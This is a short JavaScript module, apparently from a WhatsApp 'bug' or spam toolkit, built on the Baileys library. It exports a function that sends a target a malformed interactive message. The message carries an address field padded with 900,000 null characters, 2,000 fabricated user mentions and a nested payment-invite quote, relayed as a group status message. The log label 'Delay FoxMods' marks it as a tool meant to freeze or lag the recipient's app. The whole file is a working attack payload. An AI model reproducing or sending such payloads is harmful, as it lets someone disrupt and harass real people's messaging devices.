'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function InVisDelayLoc(foxspam, target, ptcp = true) {
  const msg = generateWAMessageFromContent(
    target,
    {
      interactiveResponseMessage: {
        body: {
          text: "\r",
          format: "DEFAULT"
        },

        nativeFlowResponseMessage: {
          name: "address_message",
          paramsJson: JSON.stringify({
            values: {
              in_pin_code: "999999",
              building_name: "CT",
              landmark_area: "X",
              address: "XT",
              tower_number: "Y7d",
              city: "Medan",
              name: "Besi",
              phone_number: "999999999999",
              house_number: "xxx",
              floor_number: "xxx",
              state: "XT" + "\u0000".repeat(900000)
            }
          }),
          version: 3
        }
      },

      requestPaymentMessage: {
        contextInfo: {
          quotedMessage: {
            paymentInviteMessage: {
              serviceType: 3,
              expiryTimestamp: Date.now() + 1814400000
            }
          },

          mentionedJid: Array.from(
            { length: 2000 },
            (_, y) => `6285983729${y + 1}@s.whatsapp.net`
          )
        }
      }
    },
    { userJid: target }
  )

  await foxspam.relayMessage(
    target,
    {
      groupStatusMessageV2: {
        message: msg.message
      }
    },
    ptcp
      ? { messageId: msg.key.id, participant: { jid: target } }
      : { messageId: msg.key.id }
  )

  console.log("─────「 ⏤ Delay FoxMods 」─────")
}

module.exports = { InVisDelayLoc: InVisDelayLoc };
